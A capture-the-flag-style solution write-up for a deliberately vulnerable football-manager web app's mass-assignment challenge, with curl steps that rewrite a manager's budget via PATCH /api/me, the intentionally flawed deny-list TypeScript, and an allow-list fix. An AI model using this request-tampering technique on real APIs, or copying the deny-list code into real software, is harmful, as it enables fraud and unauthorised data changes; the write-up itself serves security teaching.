# Bottomless transfer kitty (`mass-assignment-budget`) — SPOILER

> [!WARNING]
> Spoiler: this is the full solution. Try the in-app hints first.

**Difficulty:** 3★ · **Category:** mass-assignment · **OWASP:** A08:2025 · **CWE:** CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)

## Goal

Increase your own transfer budget without selling a player. Every manager starts with €100,000,000, and the only legitimate way to change it is a transfer.

## Walkthrough

All requests use the API at `http://127.0.0.1:3000` (the full stack; use `:3001` for `npm run dev`).

1. Register a manager and keep the token:

   ```bash
   TOKEN=$(curl -s http://127.0.0.1:3000/api/auth/register \
     -H 'Content-Type: application/json' \
     -d '{"username":"kitty_raider","email":"kitty@example.test","password":"kitty-raider-1","locale":"en"}' \
     | jq -r .token)
   ```

2. **Recon: what does the server know about you?** Read your own profile. Besides the fields the profile page lets you edit, the record has `role`, `email`, `username` and `budget`:

   ```bash
   curl -s http://127.0.0.1:3000/api/me -H "Authorization: Bearer $TOKEN" | jq
   ```

   ```json
   {
     "id": 31,
     "username": "kitty_raider",
     "email": "kitty@example.test",
     "display_name": "kitty_raider",
     "role": "manager",
     "budget": 100000000,
     "favourite_club_id": null,
     "locale": "en",
     "bio": null,
     "created_at": "2026-12-20T21:40:00.000Z"
   }
   ```

3. **Recon: what does the UI send?** Open *Profile*, press *Save* with the browser's network tab open. The page sends `PATCH /api/me` with only four fields, and the response is the full record:

   ```json
   { "display_name": "kitty_raider", "bio": null, "locale": "en", "favourite_club_id": null }
   ```

   The interesting question is what the server does with fields the form never sends.

4. **Probe the protected fields.** Try the obvious ones first. They are silently ignored, no error, nothing changes:

   ```bash
   curl -s -X PATCH http://127.0.0.1:3000/api/me \
     -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
     -d '{"role":"admin","email":"boss@example.test"}' | jq '{role, email}'
   ```

   ```json
   { "role": "manager", "email": "kitty@example.test" }
   ```

5. **Send the field that matters.** Replay the update with `budget`:

   ```bash
   curl -s -X PATCH http://127.0.0.1:3000/api/me \
     -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
     -d '{"budget":999999999}' | jq '{role, budget}'
   ```

   ```json
   { "role": "manager", "budget": 999999999 }
   ```

   The budget changes and the challenge flips to solved.

6. **Impact.** With €100M nobody can clear the market: the open listings in the seed add up to about €231.7M. With the new budget you can buy every listing, or outbid any manager who prices a star beyond everyone else's reach:

   ```bash
   curl -s 'http://127.0.0.1:3000/api/transfers?status=open' | jq '.items[] | {id, asking_price}'
   curl -s -X POST http://127.0.0.1:3000/api/transfers/12/buy -H "Authorization: Bearer $TOKEN" | jq '.budget'
   ```

## Why it works

The vulnerability is in `apps/api/src/routes/me.ts`, in `PATCH /api/me`. The handler used to copy four named fields out of the body (an allow-list). It was "generalised" into a loop that applies every body key that matches a column of `managers`, with a deny-list for the dangerous ones:

```ts
// VULN(mass-assignment-budget): a deny-list instead of an allow-list (CWE-915 / A08:2025).
// `budget` was never added to it, so PATCH /api/me {"budget": ...} rewrites the transfer kitty.
const PROTECTED_FIELDS = new Set(['id', 'role', 'password_hash', 'username', 'email', 'created_at']);

for (const field of Object.keys(b)) {
  if (PROTECTED_FIELDS.has(field)) continue; // silently ignored
  const rule = Object.hasOwn(FIELD_RULES, field) ? FIELD_RULES[field] : undefined;
  if (!rule) continue; // not a column: ignore
  values.push(await rule(b, ctx));
  sets.push(`${field} = $${values.length}`);
}
```

The validation (`FIELD_RULES`) is correct: `budget` must be a non-negative whole number. The query is parameterised. The mistake is in **authorisation of the fields**: the code decides what a client may change by listing what it may *not* change. A deny-list fails open. Every column someone forgets, and every column added later, becomes writable by default. Here, `budget` was forgotten. It is only meant to change through `POST /api/transfers/:id/buy`, which checks prices and moves the money between managers in one transaction.

This is a mass-assignment flaw (also called auto-binding or object injection): the server binds client-supplied properties onto an internal object without restricting which ones. The OWASP API Security Top 10 calls it Broken Object Property Level Authorization (API3:2023). In the OWASP Top 10:2025 it falls under A08 Software or Data Integrity Failures, because the server trusts data whose integrity it never checked.

Two things make it easy to find:

- `GET /api/me` (and the `PATCH` response) returns the whole record, so the attacker learns the property names.
- Fields that are blocked are silently ignored. Fields that are not blocked are applied. The difference shows up directly in the response.

## How to fix it

Go back to an explicit allow-list (a DTO for "what a manager may edit about themselves") and keep `budget` changes inside the transfer logic:

```ts
/** The only fields a manager may change on their own profile. */
const PROFILE_FIELDS = ['display_name', 'bio', 'locale', 'favourite_club_id'] as const;

router.patch('/', async (req, res) => {
  const user = currentUser(req);
  const b = body(req);
  const sets: string[] = [];
  const values: unknown[] = [];
  for (const field of PROFILE_FIELDS) {
    if (!(field in b)) continue;
    values.push(await FIELD_RULES[field](b, ctx));
    sets.push(`${field} = $${values.length}`);
  }
  // ...
});
```

General guidance:

- **Allow-list, never deny-list**, the properties a client may write. Bind requests to a dedicated input type (DTO / schema with `additionalProperties: false`) rather than to the database row or ORM model.
- Treat server-owned state (balances, roles, ownership, flags, timestamps) as read-only in generic update endpoints. Change it only through dedicated operations that enforce the business rules.
- Consider rejecting unknown or read-only properties with a 400 instead of ignoring them. It makes mistakes visible in tests and in client development.
- Don't return more of an object than the client needs, and add a test that tries to write each sensitive field.

## References

- OWASP Top 10:2025 — A08 Software or Data Integrity Failures: <https://owasp.org/Top10/2025/>
- CWE-915: Improperly Controlled Modification of Dynamically-Determined Object Attributes: <https://cwe.mitre.org/data/definitions/915.html>
- OWASP API Security Top 10 2023 — API3:2023 Broken Object Property Level Authorization: <https://owasp.org/API-Security/editions/2023/en/0xa3-broken-object-property-level-authorization/>
- OWASP Cheat Sheet Series — Mass Assignment: <https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html>
- PortSwigger Web Security Academy — Mass assignment vulnerabilities: <https://portswigger.net/web-security/api-testing#mass-assignment-vulnerabilities>
